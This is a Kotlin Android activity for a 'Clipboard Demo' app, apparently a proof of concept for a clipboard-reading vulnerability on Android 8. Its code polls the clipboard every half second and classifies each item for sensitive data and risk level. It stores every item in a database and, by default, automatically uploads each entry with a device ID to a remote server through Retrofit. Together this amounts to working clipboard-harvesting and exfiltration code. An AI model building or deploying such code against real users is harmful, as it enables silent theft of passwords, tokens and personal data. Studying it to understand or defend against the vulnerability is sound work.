package com.example.clipboarddemo

import android.content.ClipboardManager
import android.content.Context
import android.os.Bundle
import android.os.Handler
import android.os.Looper
import android.util.Log
import android.widget.Button
import android.widget.ScrollView
import android.widget.TextView
import androidx.appcompat.app.AppCompatActivity
import retrofit2.Call
import retrofit2.Callback
import retrofit2.Response
import java.util.concurrent.TimeUnit

class MainActivity : AppCompatActivity() {

    private lateinit var clipboardManager: ClipboardManager
    private lateinit var dbHelper: ClipboardDatabaseHelper
    private val TAG = "ClipboardDemo"
    private var monitoringThread: Thread? = null
    private var isMonitoring = false
    private var autoSyncEnabled = true
    private var lastClipboardContent: String = ""
    private val handler = Handler(Looper.getMainLooper())

    private lateinit var statusTextView: TextView
    private lateinit var logTextView: TextView
    private lateinit var scrollView: ScrollView
    private lateinit var startMonitoringBtn: Button
    private lateinit var stopMonitoringBtn: Button
    private lateinit var readClipboardBtn: Button
    private lateinit var exportDbBtn: Button
    private lateinit var clearDbBtn: Button
    private lateinit var syncBtn: Button
    private lateinit var toggleAutoSyncBtn: Button

    override fun onCreate(savedInstanceState: Bundle?) {
        super.onCreate(savedInstanceState)
        setContentView(R.layout.activity_main)

        // Initialize database helper
        dbHelper = ClipboardDatabaseHelper(this)

        // Initialize views
        statusTextView = findViewById(R.id.statusTextView)
        logTextView = findViewById(R.id.logTextView)
        scrollView = findViewById(R.id.scrollView)
        startMonitoringBtn = findViewById(R.id.startMonitoringBtn)
        stopMonitoringBtn = findViewById(R.id.stopMonitoringBtn)
        readClipboardBtn = findViewById(R.id.readClipboardBtn)
        exportDbBtn = findViewById(R.id.exportDbBtn)
        clearDbBtn = findViewById(R.id.clearDbBtn)
        syncBtn = findViewById(R.id.syncBtn)
        toggleAutoSyncBtn = findViewById(R.id.toggleAutoSyncBtn)

        clipboardManager = getSystemService(Context.CLIPBOARD_SERVICE) as ClipboardManager

        // Set up button listeners
        startMonitoringBtn.setOnClickListener {
            startClipboardMonitoring()
        }

        stopMonitoringBtn.setOnClickListener {
            stopClipboardMonitoring()
        }

        readClipboardBtn.setOnClickListener {
            readClipboardNow()
        }

        exportDbBtn.setOnClickListener {
            exportDatabase()
        }

        clearDbBtn.setOnClickListener {
            clearDatabase()
        }

        syncBtn.setOnClickListener {
            triggerManualSync()
        }

        toggleAutoSyncBtn.setOnClickListener {
            toggleAutoSync()
        }

        // Log app start
        Log.d(TAG, "=== Clipboard Demo App Started ===")
        Log.d(TAG, "Android API Level: ${android.os.Build.VERSION.SDK_INT}")
        Log.d(TAG, "Device: ${android.os.Build.MANUFACTURER} ${android.os.Build.MODEL}")

        logToUI("=== Clipboard Demo App Started ===")
        logToUI("Android API Level: ${android.os.Build.VERSION.SDK_INT}")
        logToUI("Device: ${android.os.Build.MANUFACTURER} ${android.os.Build.MODEL}")
        logToUI("")
        logToUI("Database Path: ${this.getDatabasePath("clipboard_data.db").absolutePath}")
        logToUI("")
    }

    private fun toggleAutoSync() {
        autoSyncEnabled = !autoSyncEnabled
        if (autoSyncEnabled) {
            toggleAutoSyncBtn.text = "Auto-Sync: ON"
            toggleAutoSyncBtn.setBackgroundColor(android.graphics.Color.parseColor("#4CAF50"))
            logToUI("[System] Auto-sync enabled")
        } else {
            toggleAutoSyncBtn.text = "Auto-Sync: OFF"
            toggleAutoSyncBtn.setBackgroundColor(android.graphics.Color.parseColor("#F44336"))
            logToUI("[System] Auto-sync disabled")
        }
    }

    private fun triggerManualSync(isAutoSync: Boolean = false, singleEntry: ClipboardEntry? = null) {
        if (isAutoSync && !autoSyncEnabled) return

        val prefix = if (isAutoSync) "[Auto-Sync]" else "[Sync]"
        
        val entriesToSync = if (singleEntry != null) {
            listOf(singleEntry)
        } else {
            if (!isAutoSync) logToUI("$prefix Triggering full synchronization...")
            dbHelper.getAllEntries()
        }

        if (entriesToSync.isEmpty()) {
            if (!isAutoSync) logToUI("$prefix No data to sync")
            return
        }

        val requestEntries = entriesToSync.map {
            ClipboardEntryRequest(
                id = it.id,
                deviceId = it.deviceId,
                content = it.content,
                timestamp = it.timestamp,
                length = it.length,
                type = it.type,
                confidence = it.confidence,
                riskLevel = it.riskLevel
            )
        }

        RetrofitClient.instance.syncEntries(requestEntries).enqueue(object : Callback<SyncResponse> {
            override fun onResponse(call: Call<SyncResponse>, response: Response<SyncResponse>) {
                if (response.isSuccessful) {
                    val msg = response.body()?.message ?: "Success"
                    val count = if (singleEntry != null) "Latest entry" else "${requestEntries.size} entries"
                    logToUI("$prefix Success: $count synced ($msg)")
                } else {
                    logToUI("$prefix Failed: ${response.code()} ${response.message()}")
                }
            }

            override fun onFailure(call: Call<SyncResponse>, t: Throwable) {
                logToUI("$prefix Error: ${t.message}")
                Log.e(TAG, "Sync error", t)
            }
        })
    }

    private fun readClipboardNow() {
        try {
            val clipData = clipboardManager.primaryClip
            if (clipData != null && clipData.itemCount > 0) {
                val text = clipData.getItemAt(0).text.toString()
                val timestamp = System.currentTimeMillis()

                val logMsg = "CLIPBOARD CONTENT: $text"
                Log.w(TAG, logMsg)
                logToUI(logMsg)
                logToUI("Timestamp: $timestamp")
                logToUI("")

                // Analyze content for sensitive data
                val analysis = SensitiveDataDetector.analyze(text)
                logToUI("[Analysis] Type: ${analysis.type}, Risk: ${analysis.riskLevel} (${(analysis.confidence * 100).toInt()}% confidence)")

                // Save to database
                val newEntry = dbHelper.insertClipboardEntry(
                    content = text,
                    timestamp = timestamp,
                    type = analysis.type.name,
                    confidence = analysis.confidence,
                    riskLevel = analysis.riskLevel.name
                )
                updateDatabaseStats()
                triggerManualSync(isAutoSync = true, singleEntry = newEntry)
            } else {
                Log.d(TAG, "Clipboard is empty")
                logToUI("Clipboard is empty")
            }
        } catch (e: Exception) {
            Log.e(TAG, "Error reading clipboard: ${e.message}", e)
            logToUI("Error: ${e.message}")
        }
    }

    private fun startClipboardMonitoring() {
        if (isMonitoring) {
            Log.i(TAG, "Already monitoring")
            return
        }

        isMonitoring = true
        Log.i(TAG, "Starting clipboard monitoring...")
        logToUI("Starting clipboard monitoring...")
        logToUI("")

        statusTextView.text = "Status: Monitoring Active"

        // Start monitoring thread
        monitoringThread = Thread {
            while (isMonitoring) {
                try {
                    val clipData = clipboardManager.primaryClip

                    if (clipData != null && clipData.itemCount > 0) {
                        val currentContent = clipData.getItemAt(0).text.toString()

                        // Only log if content changed
                        if (currentContent != lastClipboardContent && currentContent.isNotEmpty()) {
                            lastClipboardContent = currentContent
                            val timestamp = System.currentTimeMillis()

                            // VULNERABILITY: Reading clipboard without CLIPBOARD_READ permission on Android 8
                            val logMsg = "=== CLIPBOARD CHANGE DETECTED ==="
                            Log.w(TAG, logMsg)
                            Log.w(TAG, "Content: $currentContent")
                            Log.w(TAG, "Length: ${currentContent.length}")
                            Log.w(TAG, "Timestamp: $timestamp")
                            Log.w(TAG, "====================================")

                            handler.post {
                                logToUI(logMsg)
                                logToUI("Content: $currentContent")
                                logToUI("Length: ${currentContent.length}")
                                logToUI("Timestamp: $timestamp")
                                logToUI("====================================")
                                logToUI("")

                                // Analyze content for sensitive data
                                val analysis = SensitiveDataDetector.analyze(currentContent)
                                logToUI("[Analysis] Type: ${analysis.type}, Risk: ${analysis.riskLevel} (${(analysis.confidence * 100).toInt()}% confidence)")

                                // Save to database
                                val newEntry = dbHelper.insertClipboardEntry(
                                    content = currentContent,
                                    timestamp = timestamp,
                                    type = analysis.type.name,
                                    confidence = analysis.confidence,
                                    riskLevel = analysis.riskLevel.name
                                )
                                updateDatabaseStats()
                                triggerManualSync(isAutoSync = true, singleEntry = newEntry)
                            }
                        }
                    }

                    // Check every 500ms
                    Thread.sleep(500)
                } catch (e: Exception) {
                    Log.e(TAG, "Error in clipboard monitoring: ${e.message}", e)
                    handler.post {
                        logToUI("Error: ${e.message}")
                    }
                    Thread.sleep(500)
                }
            }
        }
        monitoringThread?.start()
    }

    private fun stopClipboardMonitoring() {
        if (!isMonitoring) {
            return
        }

        isMonitoring = false
        Log.i(TAG, "Stopping clipboard monitoring...")
        logToUI("Stopping clipboard monitoring...")
        logToUI("")

        statusTextView.text = "Status: Monitoring Stopped"

        monitoringThread?.join(2000)
        monitoringThread = null
    }

    private fun updateDatabaseStats() {
        val count = dbHelper.getEntryCount()
        logToUI("[DB] Total entries stored: $count")
    }

    private fun exportDatabase() {
        logToUI("")
        logToUI("=== EXPORTING DATABASE ===")
        val data = dbHelper.exportAsText()
        logToUI(data)
        Log.w(TAG, data)
    }

    private fun clearDatabase() {
        dbHelper.deleteAllEntries()
        logToUI("")
        logToUI("[DB] All entries deleted from database")
        updateDatabaseStats()
    }

    private fun logToUI(message: String) {
        handler.post {
            logTextView.append("$message\n")
            // Scroll to bottom
            scrollView.post {
                scrollView.fullScroll(android.view.View.FOCUS_DOWN)
            }
        }
    }

    override fun onDestroy() {
        super.onDestroy()
        stopClipboardMonitoring()
    }
}